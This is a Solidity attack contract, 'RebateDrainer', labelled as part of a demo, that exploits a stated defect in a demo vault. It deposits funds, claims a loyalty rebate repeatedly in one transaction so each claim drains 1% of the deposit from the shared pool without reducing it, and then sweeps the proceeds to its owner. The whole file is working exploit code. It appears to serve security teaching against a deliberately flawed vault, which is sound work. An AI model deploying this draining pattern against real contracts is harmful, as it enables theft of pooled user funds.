// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IDemoVault} from "./IDemoVault.sol";

/// @title RebateDrainer
/// @notice ATTACK CONTRACT FOR THE DEMO. Exploits defect 2 of `VaultCore`: it claims the loyalty
///         rebate in a loop. Every claim pays 1% of its deposit out of the shared pool and
///         reduces nothing, so the deposit can still be withdrawn in full afterwards.
/// @dev Works against either twin through `IDemoVault`.
contract RebateDrainer {
    IDemoVault public immutable VAULT;
    address public immutable OWNER;

    error NotOwner();
    error TransferFailed();

    constructor(IDemoVault vault) {
        VAULT = vault;
        OWNER = msg.sender;
    }

    /// @notice Step 1: become a member with `msg.value`.
    function prime() external payable {
        VAULT.deposit{value: msg.value}();
    }

    /// @notice Step 2: claim the rebate `rounds` times in one transaction.
    function drain(uint256 rounds) external returns (uint256 taken) {
        if (msg.sender != OWNER) revert NotOwner();
        for (uint256 i = 0; i < rounds; ++i) {
            taken += VAULT.claimLoyaltyRebate();
        }
    }

    receive() external payable {}

    function sweep() external {
        if (msg.sender != OWNER) revert NotOwner();
        (bool ok,) = OWNER.call{value: address(this).balance}("");
        if (!ok) revert TransferFailed();
    }
}
